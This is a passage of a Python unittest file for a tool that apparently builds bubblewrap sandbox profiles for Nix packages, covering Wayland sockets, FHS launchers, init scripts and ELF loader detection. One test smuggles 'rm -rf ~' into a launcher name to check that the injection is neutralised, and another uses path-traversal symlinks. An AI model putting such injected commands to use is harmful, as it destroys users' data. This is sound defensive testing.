                        "xdg-run/speech-dispatcher:ro",
                        "xdg-download",
                    ],
                )
            ),
            ["wayland", "pulseaudio"],
        )

        # waylandSecurityContext = "require": the launcher never passes the
        # plain socket, so the `wayland` socket is dropped; a compositor
        # socket granted as a path still counts (no security context there)
        def opts(p, mode):
            return p | {"options": {"waylandSecurityContext": mode}}

        both = prof(["wayland", "pulseaudio"], ["xdg-run/wayland-0"])
        self.assertEqual(f(opts(both, "require")), ["pulseaudio", "xdg-run/wayland-0"])
        self.assertEqual(
            f(opts(prof(["wayland"], ["xdg-run/wayland-0"]), "require")), ["xdg-run/wayland-0"]
        )
        self.assertEqual(f(opts(prof(["wayland"]), "require")), [])
        for mode in ("auto", "off"):
            self.assertEqual(f(opts(prof(["wayland"]), mode)), ["wayland"], mode)
        self.assertEqual(f(prof(["wayland"])), ["wayland"])
        # classify runs: no profile options, the global value is passed in
        self.assertEqual(f(prof(["wayland"]), "require"), [])
        self.assertEqual(f(prof(["wayland"]), "auto"), ["wayland"])
        # the profile's own options win over the passed-in value
        self.assertEqual(f(opts(prof(["wayland"]), "auto"), "require"), ["wayland"])
        self.assertEqual(
            f(prof(["pulseaudio"], ["!xdg-run/pipewire-0", "!xdg-run/pipewire-0-manager"])),
            ["pulseaudio"],
        )
        self.assertEqual(
            f(prof([], ["xdg-run/pipewire-0-manager:ro"])), ["xdg-run/pipewire-0-manager:ro"]
        )

    def test_report_chromium_spawn_off(self):
        # docs/spawn.md 6.4: while Spawn is off, the report says that zypak
        # needs it instead of offering chromiumSandbox = "zypak" as the fix
        from flatnix_mkprofile.cli import _row_lines

        off = {"available": False, "status": "off (Flatpak enabled, see warning)"}
        on = {"available": True, "status": "on (flatnix-flatpak-portal.service)"}
        browser = {
            "package": "browser-1",
            "decision": "passthrough",
            "reason": "chromium-own-sandbox",
            "groups": [],
        }
        electron = {
            "package": "el-1",
            "decision": "wrapped",
            "reason": None,
            "groups": [
                {
                    "appId": "org.x.El",
                    "method": "flathub",
                    "source": "flathub",
                    "innerSandbox": "disabled",
                    "innerSandboxDisabled": ["ELECTRON_DISABLE_SANDBOX=1"],
                }
            ],
        }
        for r, what in ((browser, "NOT sandboxed by flatnix"), (electron, "is DISABLED")):
            text = "\n".join(_row_lines(r, off))
            self.assertIn(what, text)
            self.assertIn(
                'chromiumSandbox = "zypak" would keep it but needs Spawn, which is'
                " off (Flatpak enabled, see warning)",
                text,
            )
            for spawn in (on, None):
                text = "\n".join(_row_lines(r, spawn))
                self.assertIn('chromiumSandbox = "zypak" keeps it', text)
                self.assertNotIn("needs Spawn", text)


class FhsMode(unittest.TestCase):
    """FHS mode (architecture.md 5.10)."""

    def plan(self, fhs_env):
        from flatnix_mkprofile.wrap import Plan

        p = Plan.__new__(Plan)
        p.fhs = FM.FhsMode(fhs_env, None)
        return p

    def test_no_bwrap_option_is_known(self):
        # F1: the options a real launcher (Steam) sets are dropped and
        # reported like any other (no per-tool table)
        p = self.plan(
            {
                "extraBwrapArgs": [
                    "--bind /etc/zoneinfo /usr/share/zoneinfo",
                    "--bind-try  /tmp/dumps /tmp/dumps",
                ]
            }
        )
        out, check = p.fhs.fhs_dropped()
        self.assertTrue(check)
        self.assertEqual(len(out), 2)
        self.assertIn("extraBwrapArgs --bind-try /tmp/dumps /tmp/dumps: not applied", out[1])
        for d in out:
            self.assertIn("not applied", d)
        self.assertEqual(self.plan({}).fhs.fhs_dropped(), ([], False))
        out, check = self.plan({"extraPreBwrapCmds": " x "}).fhs.fhs_dropped()
        self.assertTrue(check)

    def test_launcher_by_absolute_path(self):
        # A desktop entry, D-Bus service or unit naming a launcher by its
        # path ($out/bin/<name>, a link to the bubblewrap script) runs the
        # launcher's init script; the bubblewrap script is not in the
        # sandbox. Bare names map to command.binaries in every mode.
        import tempfile

        from flatnix_mkprofile.wrap import SELF

        init = "/nix/store/" + "i" * 32 + "-launchers/bin/app"
        with tempfile.TemporaryDirectory() as d:
            real = os.path.join(d, "app-bwrap")
            with open(real, "w") as f:
                f.write("bwrap\n")
            os.makedirs(os.path.join(d, "out/bin"))
            own = os.path.join(d, "out/bin/app")
            os.symlink(real, own)

            class G:
                owners = {SELF}
                binaries = {"app": init}

            g = G()
            p = self.plan({"rootfs": "/r"})
            p.fhs.fhs_inits = {real: init}
            self.assertEqual(p.own_program(g, own), init)
            self.assertEqual(p.own_program(g, real), init)
            self.assertEqual(p.own_program(g, "app"), init)
            self.assertEqual(p.own_program(g, "other"), "other")
            self.assertEqual(p.own_program(g, "/bin/sh"), "/bin/sh")
            self.assertEqual(p.own_exec_line(g, f"{own} --x  %U"), f"{init} --x  %U")
            self.assertEqual(p.own_exec_line(g, f"env A=1 {own} --x"), f"env A=1 {init} --x")
            self.assertEqual(p.own_exec_line(g, "app --daemon"), f"{init} --daemon")
            # quoted, relative or unknown program words are left alone
            for line in (f'"{own}" --x', "./app", "/bin/sh -c app", "env -S app"):
                self.assertEqual(p.own_exec_line(g, line), line)
            # outside FHS mode nothing is rewritten in unparsed lines, and an
            # absolute path stays as written
            q = self.plan(None)
            q.fhs.fhs_inits = {}
            self.assertEqual(q.own_exec_line(g, f"{own} --x"), f"{own} --x")
            self.assertEqual(q.own_program(g, own), own)
            self.assertEqual(q.own_program(g, "app"), init)

    def test_launcher_inits(self):
        # A wrapper around a launcher (wrapProgram: bin/<name> execs
        # bin/.<name>-wrapped, a link to the bubblewrap script) reaches the
        # bubblewrap script by its path, which is not in the sandbox: the
        # profile maps each script to its launcher's init, for the launcher
        # to link. Only scripts outside the closure and inits inside it.
        from flatnix_mkprofile import wrap as W

        script = "/nix/store/" + "b" * 32 + "-app-bwrap"
        other = "/nix/store/" + "c" * 32 + "-other-bwrap"
        launchers = "/nix/store/" + "d" * 32 + "-app-flatnix-fhs-launchers"
        init = launchers + "/bin/.app-wrapped"

        class G:
            store_closure = [launchers, "/nix/store/" + "e" * 32 + "-app"]

        p = self.plan({"rootfs": "/r"})
        p.fhs.pkg = {"name": "app-1.0"}
        p.fhs.fhs_inits = {script: init, other: "/nix/store/" + "f" * 32 + "-x/bin/y"}
        self.assertEqual(p.fhs.fhs_launcher_inits(G()), {script: init})
        G.store_closure = G.store_closure + [script]
        self.assertEqual(p.fhs.fhs_launcher_inits(G()), {})
        G.store_closure = [launchers]
        p.fhs.fhs_inits = {
            f"/nix/store/{i:032d}-s-bwrap": init for i in range(FM.FHS_LAUNCHER_INITS_MAX + 1)
        }
        with self.assertRaises(W.BuildError) as cm:
            p.fhs.fhs_launcher_inits(G())
        # the error says what to do, as the other FHS build errors do
        self.assertIn("apps.app.enable = false", str(cm.exception))
        self.assertIn('exclude = [ "app" ]', str(cm.exception))
        self.assertIn("fhs.enable = false", str(cm.exception))

    def test_multiarch_filter_flag(self):
        # F2: the root's grant is flagged while it is in effect
        from flatnix_mkprofile.fhsmode import FHS_MULTIARCH_LAYER, FhsMode

        def prof(layers, feats):
            return {
                "match": {"layers": layers},
                "permissions": {"context": {"features": feats}},
            }

        f = FhsMode.fhs_multiarch_filter
        self.assertTrue(f(prof(["strict", FHS_MULTIARCH_LAYER], ["multiarch"])))
        self.assertTrue(f(prof(["strict", FHS_MULTIARCH_LAYER], ["if:multiarch:true"])))
        # removed again by the user's --disallow=multiarch
        self.assertFalse(f(prof(["strict", FHS_MULTIARCH_LAYER], [])))
        # granted by Flathub metadata, not by the FHS root: not this flag
        # (the report's multiarch CHECK covers it: MultiarchGrants)
        self.assertFalse(f(prof(["flathub"], ["multiarch"])))
        self.assertFalse(f({}))

    def test_per_launcher_init(self):
        # F4: each launcher (bubblewrap script) runs its own /init, i.e. its
        # own runScript; a launcher whose /init cannot be found fails the
        # build with the package, the launchers and what to do
        import tempfile

        from flatnix_mkprofile import fhs as F
        from flatnix_mkprofile import wrap as W

        with tempfile.TemporaryDirectory() as tmp:
            store = os.path.realpath(tmp)
            old = W.STORE
            set_store(store)
            try:
                rootfs = store + "/r-root"
                pkg = store + "/p-pkg"
                os.makedirs(pkg + "/bin")
                # the package's own (non-launcher) program
                with open(pkg + "/bin/own", "w") as fh:
                    fh.write(f"#!/bin/sh\nexec bwrap {rootfs}\n")
                for n in ("l1", "l2"):
                    with open(f"{store}/{n}-init", "w") as fh:
                        fh.write(f'#!/bin/bash\nsource /etc/profile\nexec /run-{n} "$@"\n')
                    with open(f"{store}/{n}-launch", "w") as fh:
                        fh.write(
                            f"#!/bin/sh\ncmd=(\n  bwrap --ro-bind {rootfs}/usr /usr \\\n"
                            f'  --symlink {store}/{n}-init /init \\\n  {store}/c-init "$@"\n)\n'
                        )
                os.symlink(store + "/l1-launch", pkg + "/bin/a")
                os.symlink(store + "/l1-launch", pkg + "/bin/a-alias")
                os.symlink(store + "/l2-launch", pkg + "/bin/b")
                init = store + "/f-flatnix-fhs-init"

                def plan(out):
                    res = F.write_launchers(out, [pkg], rootfs, init, "/bin/sh")
                    p = self.plan({"rootfs": rootfs, "launchers": out})
                    p.fhs.pkg = {"name": "p-1.0", "pname": "p"}
                    p.fhs.find_fhs_launchers()
                    return res, p

                res, p = plan(tmp + "/o1")
                self.assertEqual(res["errors"], [])
                # the same script under two names is one launcher
                self.assertEqual(
                    [(x["path"], x["entries"]) for x in res["launchers"]],
                    [
                        (store + "/l1-launch", ["bin/a", "bin/a-alias"]),
                        (store + "/l2-launch", ["bin/b"]),
                    ],
                )
                self.assertEqual(p.fhs.fhs_launchers, {store + "/l1-launch", store + "/l2-launch"})
                for n in ("l1", "l2"):
                    with open(p.fhs.fhs_inits[f"{store}/{n}-launch"]) as fh:
                        # flatnix's init, then the launcher's own /init
                        # without the host's setuid wrapper directory
                        self.assertTrue(
                            fh.read().endswith(
                                f"\n# /init: {store}/{n}-init\nsource {init}\n"
                                "source /etc/profile\nPATH=${PATH#/run/wrappers/bin:}\n"
                                f'exec /run-{n} "$@"\n'
                            )
                        )
                self.assertEqual(
                    p.fhs.fhs_inits,
                    {
                        store + "/l1-launch": tmp + "/o1/bin/a",
                        store + "/l2-launch": tmp + "/o1/bin/b",
                    },
                )

                # passthru.flatnixFhs: one runScript for two scripts is ambiguous
                given = F.plan_launchers([pkg], rootfs, given_init=store + "/g-run")
                self.assertEqual(len(given["errors"]), 2)
                self.assertIn("one runScript for 2", given["errors"][0]["reason"])

                # no /init, and two /init: cannot be told apart
                with open(store + "/l3-launch", "w") as fh:
                    fh.write(f"#!/bin/sh\nexec bwrap --ro-bind {rootfs}/usr /usr -- /x\n")
                os.symlink(store + "/l3-launch", pkg + "/bin/c")
                with open(store + "/l4-launch", "w") as fh:
                    fh.write(
                        f"bwrap {rootfs} --symlink {store}/l1-init /init"
                        f" --symlink '{store}/l2-init' '/init'\n"
                    )
                os.symlink(store + "/l4-launch", pkg + "/bin/d")
                res = F.plan_launchers([pkg], rootfs)
                self.assertEqual([e["entries"] for e in res["errors"]], [["bin/c"], ["bin/d"]])
                self.assertIn("mounts no `--symlink", res["errors"][0]["reason"])
                self.assertIn("mounts several /init", res["errors"][1]["reason"])
                with self.assertRaises(W.BuildError) as cm:
                    plan(tmp + "/o2")
                msg = str(cm.exception)
                for want in (
                    "p-1.0",
                    "bin/c (" + store + "/l3-launch)",
                    "bin/d (",
                    "apps.p.enable = false",
                ):
                    self.assertIn(want, msg)
                self.assertNotIn("bin/a", msg)
                # every hint is a way to leave it unsandboxed, under the
                # package's lib.getName key
                for want in ('exclude = [ "p" ]', "fhs.enable = false"):
                    self.assertIn(want, msg)
                self.assertNotIn("separate packages", msg)
                p = self.plan({"rootfs": rootfs, "launchers": tmp + "/o2"})
                p.fhs.pkg = {"name": "p-1.0"}
                with self.assertRaises(W.BuildError) as cm:
                    p.fhs.find_fhs_launchers()
                self.assertIn("apps.p.enable = false", str(cm.exception))
                self.assertNotIn("apps.p-1.0", str(cm.exception))
            finally:
                set_store(old)

    def test_init_programs(self):
        # wayland-only.md 2.6: the build-time detections follow a
        # launcher's runScript into the FHS root. An absolute FHS path
        # (`runScript = "/bin/app"`) and a bare name are resolved as inside
        # the sandbox: absolute links outside the store start again at the
        # root, `..` never leaves it, a link into the store is that store
        # path; expansions, relative words, non-exec lines and names the
        # root does not have give nothing
        import tempfile

        from flatnix_mkprofile import fhs as F
        from flatnix_mkprofile import wrap as W

        with tempfile.TemporaryDirectory() as tmp:
            store = os.path.realpath(tmp)
            old = W.STORE
            set_store(store)
            try:
                pkg = store + "/p-pkg"
                os.makedirs(pkg + "/bin")
                for n in ("app", "tool", "run"):
                    with open(f"{pkg}/bin/{n}", "w") as fh:
                        fh.write("#!/bin/sh\n")
                rootfs = store + "/r-root"
                os.makedirs(rootfs + "/usr/bin")
                os.makedirs(rootfs + "/usr/sbin")
                os.makedirs(rootfs + "/etc")
                os.symlink("/usr/bin", rootfs + "/bin")
                os.symlink(pkg + "/bin/app", rootfs + "/usr/bin/app")
                os.symlink(pkg + "/bin/tool", rootfs + "/usr/sbin/tool")
                # resolved inside the root: /etc/tool is the root's, and the
                # root has no /etc/secret
                os.symlink(pkg + "/bin/tool", rootfs + "/etc/tool")
                os.symlink("/etc/tool", rootfs + "/usr/bin/viaetc")
                with open(tmp + "/secret", "w") as fh:
                    fh.write("host\n")
                os.symlink("/etc/secret", rootfs + "/usr/bin/hostlink")
                os.symlink("../../../../../../../../" + tmp + "/secret", rootfs + "/usr/bin/up")
                os.symlink("loop", rootfs + "/usr/bin/loop")

                def progs(*lines):
                    init = store + "/i-init"
                    with open(init, "w") as fh:
                        fh.write("#!/bin/bash\nsource /etc/profile\n" + "\n".join(lines) + "\n")
                    return F.init_programs(init, rootfs)

                app, tool = pkg + "/bin/app", pkg + "/bin/tool"
                self.assertEqual(progs('exec /bin/app "$@"'), [app])
                self.assertEqual(progs('exec /usr/bin/../bin/app "$@"'), [app])
                self.assertEqual(progs("exec app"), [app])
                self.assertEqual(progs("exec tool --x"), [tool])
                self.assertEqual(progs("exec viaetc"), [tool])
                self.assertEqual(progs("exec A=1 B= /bin/app"), [app])
                # only the first word after exec is the program: `env` in
                # front of it is looked up as a program (the root has none
                # here), never the word after it; the detections then see
                # no evidence and X11 stays a fallback (fails closed)
                self.assertEqual(progs("exec env X=1 /bin/app"), [])
                self.assertEqual(progs("exec -a name /bin/app"), [])
                self.assertEqual(progs(f'exec {pkg}/bin/run "$@"'), [pkg + "/bin/run"])
                self.assertEqual(
                    progs("[ -n x ] && exec /bin/app", "exec /bin/app", "exec tool"), [app, tool]
                )
                for line in (
                    "/bin/app",
                    "exec $APP",
                    'exec "${APP}/bin/app"',
                    "exec `which app`",
                    "exec ./app",
                    "exec bin/app",
                    "exec /bin/none",
                    "exec none",
                    "exec /bin/hostlink",
                    "exec /bin/up",
                    "exec /bin/loop",
                    "exec /etc",
                    "exec 'unclosed",
                    "exec",
                ):
                    self.assertEqual(progs(line), [], line)
                # an /init flatnix cannot read gives nothing
                with open(store + "/py-init", "w") as fh:
                    fh.write("#!/usr/bin/python3\nexec /bin/app\n")
                self.assertEqual(F.init_programs(store + "/py-init", rootfs), [])
                # a root outside the store gives nothing
                self.assertIsNone(F.resolve_in_root(tmp + "/..", "/bin/app"))
            finally:
                set_store(old)

    def test_group_programs_follow_runscript(self):
        # wayland-only.md 2.6: in FHS mode, the programs the X11, Wayland,
        # portal and 32-bit detections search are what each launcher's
        # runScript runs, not the bubblewrap script (which never runs in the
        # sandbox); a launcher whose runScript cannot be resolved stays as
        # it is; outside FHS mode nothing changes
        from flatnix_mkprofile.wrap import SELF

        class It:
            def __init__(self, path, exec_path=None):
                self.path = path
                self.exec_path = exec_path

        launch = "/nix/store/" + "l" * 32 + "-app-bwrap"
        bare = "/nix/store/" + "b" * 32 + "-other-bwrap"
        prog = "/nix/store/" + "p" * 32 + "-app/bin/app"

        class G:
            owners = {SELF}
            bins = [It(launch), It(bare), It("/nix/store/x-plain/bin/plain")]
            desktops = [It(None, launch)]
            autostart = []

        p = self.plan({"rootfs": "/r"})
        p.fhs.fhs_programs = {launch: [prog], bare: []}
        self.assertEqual(p.group_programs(G()), [prog, bare, "/nix/store/x-plain/bin/plain"])
        q = self.plan(None)
        q.fhs.fhs_programs = {launch: [prog]}
        self.assertEqual(q.group_programs(G()), [launch, bare, "/nix/store/x-plain/bin/plain"])

    def test_group_engine_follows_runscript(self):
        # spawn.md 6.5: in FHS mode the engine detection (which sets the
        # chromiumSandbox handling) starts from what each launcher's
        # runScript runs, as group_programs does, not from the bubblewrap
        # script; its fallback for a vendor build's host started by a
        # relative path also reads the packages those programs are in.
        # Outside FHS mode nothing changes.
        from flatnix_mkprofile.wrap import SELF

        launch = "/nix/store/" + "l" * 32 + "-app-bwrap/bin/app"
        bare = "/nix/store/" + "b" * 32 + "-other-bwrap/bin/other"
        prog_root = "/nix/store/" + "p" * 32 + "-app"
        prog = prog_root + "/bin/app"
        own = "/nix/store/" + "o" * 32 + "-app-fhs"

        class It:
            def __init__(self, real, exec_path=None):
                self.path = self.real = real
                self.exec_path = exec_path

        class G:
            def __init__(self):
                self.owners = {SELF}
                self.bins = [It(launch), It(bare)]
                self.desktops = [It(None, launch)]
                self.autostart = []
                self.engine = False

        def plan(fhs_env):
            p = self.plan(fhs_env)
            p.fhs.fhs_programs = {launch: [prog], bare: []}
            p.orig = p.given = {"out": own}
            p.oti, p.scanner = ["out"], None
            return p

        calls = []

        def detect(progs, roots, scanner):
            calls.append((progs, roots))
            return None

        with mock.patch.object(W.engine_mod, "detect", detect):
            self.assertIsNone(plan({"rootfs": "/r"}).group_engine(G()))
            plan(None).group_engine(G())
        self.assertEqual(calls[0], ([prog, bare], [own, prog_root]))
        self.assertEqual(calls[1], ([launch, bare], [own]))

    def test_component_signals_follow_runscript(self):
        # architecture.md 5.1.1: in FHS mode the privileged-Wayland-client
        # signal (A1) of the package's own launchers reads what their
        # runScripts run, not the bubblewrap scripts; outside FHS mode, and
        # for other owners, the programs are the owner's own
        import stat

        from flatnix_mkprofile.wrap import SELF

        with tempfile.TemporaryDirectory() as tmp:
            store = os.path.realpath(tmp)
            old = W.STORE
            set_store(store)
            try:
                pkg = store + "/" + "a" * 32 + "-app-fhs"
                os.makedirs(pkg + "/bin")
                launch = pkg + "/bin/app"
                with open(launch, "w") as fh:
                    fh.write("#!/bin/sh\nexec bwrap\n")
                os.chmod(launch, stat.S_IRWXU)
                prog = store + "/" + "p" * 32 + "-app/bin/app"
                entry_exec = store + "/" + "e" * 32 + "-other/bin/other"

                class It:
                    exec_path = launch

                scanned = []

                class Scanner:
                    def scan(self, progs, libraries=True):
                        scanned.append(list(progs))
                        return []

                def plan(fhs_env):
                    p = self.plan(fhs_env)
                    p.fhs.fhs_programs = {launch: [prog]}
                    p.orig, p.oti, p.self_roots = {"out": pkg}, ["out"], {pkg}
                    p.items, p.scanner = [], Scanner()
                    return p

                self.assertEqual(plan({"rootfs": "/r"}).component_signals(SELF, [It()]), [])
                plan(None).component_signals(SELF, [It()])
                other = It()
                other.exec_path = entry_exec
                plan({"rootfs": "/r"}).component_signals(SELF, [other])
                # outside FHS mode the list is as before (the bin and the entry)
                self.assertEqual(scanned, [[prog], [launch, launch], [prog, entry_exec]])
            finally:
                set_store(old)

    def test_fhs_root_lib(self):
        # wayland-only.md 2.6: in FHS mode a library name the RUNPATH does
        # not resolve is looked up in the root's ld.so.conf directories,
        # followed inside the root; outside FHS mode there is no lookup
        import tempfile

        from flatnix_mkprofile import wrap as W
        from flatnix_mkprofile.wrap import SELF

        with tempfile.TemporaryDirectory() as tmp:
            store = os.path.realpath(tmp) + "/store"
            old = W.STORE
            set_store(store)
            try:
                pkg = store + "/t-tk/lib"
                os.makedirs(pkg)
                for n in ("libtk.so.3", "libgl.so.1"):
                    with open(f"{pkg}/{n}", "wb") as fh:
                        fh.write(b"\x7fELF")
                rootfs = store + "/r-root"
                os.makedirs(rootfs + "/usr/lib/x86_64-linux-gnu")
                os.symlink("/usr/lib", rootfs + "/lib64")
                os.symlink(pkg + "/libtk.so.3", rootfs + "/usr/lib/libtk.so.3")
                os.symlink(pkg + "/libgl.so.1", rootfs + "/usr/lib/x86_64-linux-gnu/libgl.so.1")
                with open(tmp + "/libhost.so", "wb") as fh:
                    fh.write(b"\x7fELF")
                os.symlink(tmp + "/libhost.so", rootfs + "/usr/lib/libhost.so")

                class G:
                    owners = {SELF}

                p = self.plan({"rootfs": rootfs, "triplet": "x86_64-linux-gnu"})
                look = p.fhs.fhs_root_lib(G())
                self.assertEqual(look("libtk.so.3"), pkg + "/libtk.so.3")
                self.assertEqual(look("libgl.so.1"), pkg + "/libgl.so.1")
                self.assertEqual(look("/lib64/libtk.so.3"), pkg + "/libtk.so.3")
                for name in ("libnone.so", "libhost.so", "x/libtk.so.3"):
                    self.assertIsNone(look(name), name)
                self.assertIsNone(self.plan(None).fhs.fhs_root_lib(G()))
            finally:
                set_store(old)

    def test_fhs_init_not_understood(self):
        # an /init flatnix cannot copy into a bash script fails the build
        # instead of a traceback or a broken launcher
        import tempfile

        from flatnix_mkprofile import fhs as F
        from flatnix_mkprofile import wrap as W

        with tempfile.TemporaryDirectory() as tmp:
            store = os.path.realpath(tmp)
            old = W.STORE
            set_store(store)
            try:
                rootfs = store + "/r-root"
                cases = {
                    "ok": b'#!/nix/store/x-bash/bin/bash\nsource /etc/profile\nexec /run "$@"\n',
                    "env": b'#!/usr/bin/env sh\n. /etc/profile\nexec /run "$@"\n',
                    "elf": b"\x7fELF\x02\x01\x01\0\xff\xfe" + b"\0" * 32,
                    "nul": b"#!/bin/bash\nsource /etc/profile\0\n",
                    "python": b"#!/usr/bin/python3\nimport os\n",
                    "noshebang": b'source /etc/profile\nexec /run "$@"\n',
                    "quoted": b'#!/bin/bash\nsource "/etc/profile"\nexec /run\n',
                    "comment": b"#!/bin/bash\nsource /etc/profile # env\nexec /run\n",
                    "none": b"#!/bin/bash\nexec /run\n",
                    "twice": b"#!/bin/bash\nsource /etc/profile\n. /etc/profile\nexec /run\n",
                }
                why = {}
                for n, data in cases.items():
                    with open(f"{store}/{n}-init", "wb") as fh:
                        fh.write(data)
                    launch = f"{store}/{n}-launch"
                    with open(launch, "w") as fh:
                        fh.write(f"bwrap {rootfs} --symlink {store}/{n}-init /init\n")
                    why[n] = F.package_init(launch)
                self.assertEqual(why["ok"], (store + "/ok-init", None))
                self.assertEqual(why["env"], (store + "/env-init", None))
                for n in ("elf", "nul"):
                    self.assertIn("is not a text file", why[n][1])
                for n in ("python", "noshebang"):
                    self.assertIn("is not a bash or sh script", why[n][1])
                for n in ("quoted", "comment", "none", "twice"):
                    self.assertIn("source /etc/profile exactly once", why[n][1])
                for n in cases:
                    if n not in ("ok", "env"):
                        self.assertIsNone(why[n][0], n)

                # passthru.flatnixFhs: the /init flatnix builds is checked too
                pkg = store + "/p-pkg"
                os.makedirs(pkg + "/bin")
                os.symlink(store + "/ok-launch", pkg + "/bin/a")
                res = F.plan_launchers([pkg], rootfs, given_init=store + "/python-init")
                self.assertEqual(res["launchers"], [])
                self.assertIn("is not a bash or sh script", res["errors"][0]["reason"])
                res = F.plan_launchers([pkg], rootfs, given_init=store + "/ok-init")
                self.assertEqual(res["errors"], [])

                # a launcher name with a newline stays in the comment line
                with open(store + "/ok-init", "w") as fh:
                    fh.write("#!/bin/bash\nsource /etc/profile\nexec /run\n")
                script = F.launcher_script(
                    "/bin/sh", store + "/f-init", store + "/ok-init", ["bin/x\nrm -rf ~"]
                )
                self.assertNotIn("\nrm -rf", script)
                self.assertTrue(
                    script.endswith(
                        f"source {store}/f-init\nsource /etc/profile\n"
                        "PATH=${PATH#/run/wrappers/bin:}\nexec /run\n"
                    )
                )
            finally:
                set_store(old)

    def test_glibc_etc_from_pt_interp(self):
        # F3: the loaders' store paths come from PT_INTERP of the root's
        # libraries, not from store names
        import tempfile

        from flatnix_mkprofile import wrap as W

        with tempfile.TemporaryDirectory() as tmp:
            store = os.path.realpath(tmp)
            old = W.STORE
            set_store(store)
            try:
                # loader packages with names no name rule would match, and a
                # decoy that looks like glibc but no library names
                l64, l32, decoy = store + "/a-libc64", store + "/b-libc32", store + "/c-glibc-2.40"
                for d in (l64, l32, decoy):
                    os.makedirs(d + "/lib")
                    os.makedirs(d + "/etc")
                    open(d + "/etc/rpc", "w").close()
                with open(l64 + "/lib/libc.so.6", "wb") as fh:
                    fh.write(_elf_with_interp(2, l64 + "/lib/ld.so"))
                with open(l32 + "/lib/libc.so.6", "wb") as fh:
                    fh.write(_elf_with_interp(1, l32 + "/lib/ld.so"))
                with open(decoy + "/lib/libz.so", "wb") as fh:
                    fh.write(_elf_with_interp(2, "/lib64/ld-linux-x86-64.so.2"))
                rootfs = store + "/r-rootfs"
                for d in ("usr/lib64", "usr/lib32"):
                    os.makedirs(f"{rootfs}/{d}")
                os.symlink("/usr/lib64", rootfs + "/lib64")  # alias, skipped
                os.symlink(l64 + "/lib/libc.so.6", rootfs + "/usr/lib64/libc.so.6")
                os.symlink(decoy + "/lib/libz.so", rootfs + "/usr/lib64/libz.so")
                os.symlink(l32 + "/lib/libc.so.6", rootfs + "/usr/lib32/libc.so.6")
                os.symlink("/usr/lib32/libc.so.6", rootfs + "/usr/lib64/libc32-alias")
                p = self.plan({"rootfs": rootfs, "triplet": "aarch64-linux-gnu"})
                closure = [l64, l32, decoy, rootfs]
                self.assertEqual(p.fhs.fhs_glibc_etc(rootfs, closure), [l64 + "/etc", l32 + "/etc"])
                # a loader outside the closure is never named
                self.assertEqual(p.fhs.fhs_glibc_etc(rootfs, [l64, rootfs]), [l64 + "/etc"])
                conf = FM.fhs_ld_so_conf(p.fhs.fhs_env)
                self.assertIn("/usr/lib/aarch64-linux-gnu", conf)
                self.assertFalse(any("x86_64" in d for d in conf))

                # a root from another builder (passthru.flatnixFhs, buildEnv)
                # whose library directories are links into the store (each
                # provided by one package) is scanned too; a relative alias
                # to a scanned directory is scanned once
                linked = store + "/s-linkroot"
                os.makedirs(linked + "/usr")
                os.symlink(l64 + "/lib", linked + "/usr/lib64")
                os.symlink(l32 + "/lib", linked + "/usr/lib32")
                os.symlink("usr/lib64", linked + "/lib64")
                os.symlink("/usr/lib32", linked + "/lib32")
                p = self.plan({"rootfs": linked, "triplet": "x86_64-linux-gnu"})
                self.assertEqual(
                    p.fhs.fhs_glibc_etc(linked, [l64, l32, linked]), [l64 + "/etc", l32 + "/etc"]
                )

                # no loader at all: empty, with a warning
                empty = store + "/t-empty"
                os.makedirs(empty + "/usr/lib")
                p = self.plan({"rootfs": empty, "triplet": "x86_64-linux-gnu"})
                err = io.StringIO()
                with contextlib.redirect_stderr(err):
                    self.assertEqual(p.fhs.fhs_glibc_etc(empty, [empty]), [])
                self.assertIn("fhs.glibcEtc is empty", err.getvalue())
            finally:
                set_store(old)

    def test_glibc_etc_cap_at_build(self):
        # more loaders than the launcher accepts fail the build, not the run
        from flatnix_mkprofile import wrap as W

        p = self.plan(
            {
                "rootfs": "/nix/store/r-root",
                "init": "/nix/store/i-init",
                "triplet": "x86_64-linux-gnu",
            }
        )
        p.fhs.fhs_dropped = lambda: ([], False)
        many = [f"/nix/store/{i}-g/etc" for i in range(FM.FHS_GLIBC_ETC_MAX + 1)]
        p.fhs.fhs_glibc_etc = lambda rootfs, closure: many
        g = type("G", (), {"store_closure": []})()
        with self.assertRaisesRegex(W.BuildError, "at most 8"):
            p.fhs.fhs_profile(g)
        p.fhs.fhs_glibc_etc = lambda rootfs, closure: many[:2]
        self.assertEqual(p.fhs.fhs_profile(g)["glibcEtc"], many[:2])


def _elf_with_interp(cls, interp):
    """A minimal little-endian ELF (class 1 = 32-bit, 2 = 64-bit) with one
    PT_INTERP program header naming `interp`."""
    import struct

    data = interp.encode() + b"\0"
    if cls == 2:
        phoff, phentsize = 64, 56
        hdr = b"\x7fELF" + bytes([2, 1, 1]) + b"\0" * 9
        hdr += struct.pack("<HHIQQQIHHHHHH", 3, 62, 1, 0, phoff, 0, 0, 64, phentsize, 1, 64, 0, 0)
        off = phoff + phentsize
        ph = struct.pack("<IIQQQQQQ", 3, 4, off, 0, 0, len(data), len(data), 1)
    else:
        phoff, phentsize = 52, 32
        hdr = b"\x7fELF" + bytes([1, 1, 1]) + b"\0" * 9
        hdr += struct.pack("<HHIIIIIHHHHHH", 3, 3, 1, 0, phoff, 0, 0, 52, phentsize, 1, 40, 0, 0)
        off = phoff + phentsize
        ph = struct.pack("<IIIIIIII", 3, off, 0, 0, len(data), len(data), 4, 1)
    return hdr + ph + data


LD32 = "/nix/store/" + "l" * 32 + "-glibc-2.40-i686/lib/ld-linux.so.2"


def _elf32(e_type=3, machine=3, interp=LD32):
    """A minimal little-endian 32-bit ELF of `e_type` and `machine` (EM_386
    = 3, EM_ARM = 40); with `interp` None, its one program header is a
    PT_LOAD instead of the PT_INTERP (a statically linked image)."""
    import struct

    img = bytearray(_elf_with_interp(1, interp or "/x"))
    struct.pack_into("<HH", img, 16, e_type, machine)
    if interp is None:
        struct.pack_into("<I", img, 52, 1)  # p_type PT_LOAD
    return bytes(img)


class CompatPrograms(unittest.TestCase):
    """docs/security-tradeoffs.md 1.3: the dynamically linked 32-bit
    programs among what an app runs (ExecScanner.compat_programs), for the
    report's CHECK on a profile without multiarch."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.store = os.path.realpath(self.tmp.name) + "/store/"
        os.makedirs(self.store)

    def tearDown(self):
        self.tmp.cleanup()

    def put(self, rel, data, mode=0o555):
        p = self.store + rel
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as f:
            f.write(data)
        os.chmod(p, mode)
        return p

    def elf32(self, e_type=3, machine=3, interp=""):
        """_elf32 whose interpreter is the 32-bit loader of a package in
        the fake store (a nixpkgs i686 or armv7l program), by default."""
        if interp == "":
